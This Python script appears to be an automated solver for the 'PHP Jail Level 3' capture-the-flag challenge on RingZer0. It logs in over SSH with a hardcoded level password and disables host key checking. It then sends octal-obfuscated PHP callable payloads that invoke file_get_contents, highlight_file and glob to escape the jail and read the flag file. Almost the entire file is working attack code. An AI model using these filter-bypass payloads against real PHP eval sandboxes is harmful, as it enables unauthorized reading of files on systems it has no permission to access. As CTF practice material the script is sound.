#!/usr/bin/env python3
import os
import pty
import re
import secrets
import select
import sys
import time

HOST = "challenges.ringzer0ctf.com"
PORT = 10225
USER = "level3"
PASSWORD = "FLAG-YlxV8cCg84zvUtt595dla5un9EW57BCL"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_{}@!#$%^&*().,+=:/?<>~-]+")


def read_until(fd, needles, timeout=20):
    end = time.time() + timeout
    buf = b""
    while time.time() < end:
        r, _, _ = select.select([fd], [], [], 0.2)
        if not r:
            continue
        chunk = os.read(fd, 8192)
        if not chunk:
            break
        buf += chunk
        text = buf.decode("utf-8", "replace")
        if any(n in text for n in needles):
            return text
    return buf.decode("utf-8", "replace")


def send(fd, line):
    os.write(fd, (line + "\r").encode())


def php_octal_for_shell(s):
    return "".join(f"\\\\{ord(ch):03o}" for ch in s)


def callable_payload(func, arg):
    return f'("{php_octal_for_shell(func)}")("{php_octal_for_shell(arg)}");'


def main():
    nonce = "VERIFY-phpjail3-" + secrets.token_hex(8)
    path = "/home/level3/flag.txt"
    payloads = [
        ("file_get_contents", "print(" + callable_payload("file_get_contents", path)[:-1] + ");"),
        ("highlight_file", callable_payload("highlight_file", path)),
        ("glob-home", "print_r(" + callable_payload("glob", "/home/level3/*")[:-1] + ");"),
    ]
    cmd = [
        "ssh", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
        "-o", "PreferredAuthentications=password", "-p", str(PORT), f"{USER}@{HOST}",
    ]
    pid, master = pty.fork()
    if pid == 0:
        os.execvp(cmd[0], cmd)
    try:
        text = read_until(master, ["password:", "yes/no"], 20)
        if "yes/no" in text:
            send(master, "yes")
            text += read_until(master, ["password:"], 10)
        if "password:" not in text:
            print(text)
            return 2
        send(master, PASSWORD)
        banner = read_until(master, ["Your input:"], 20)
        print(f"NONCE={nonce}")
        print("BANNER_SEEN=", "PHP Jail Level 3" in banner)
        for name, payload in payloads:
            print(f"=== {name} ===")
            print(f"PAYLOAD={payload}")
            send(master, payload)
            out = read_until(master, ["Your input:"], 12)
            print("OUTPUT_BEGIN")
            print(out)
            print("OUTPUT_END")
            match = FLAG_RE.search(out)
            if match:
                print(f"FLAG={match.group(0)}")
                print(f"REPRODUCED_NONCE={nonce}")
                return 0
        send(master, "exit")
    finally:
        try:
            os.kill(pid, 15)
        except ProcessLookupError:
            pass
    return 1


if __name__ == "__main__":
    sys.exit(main())
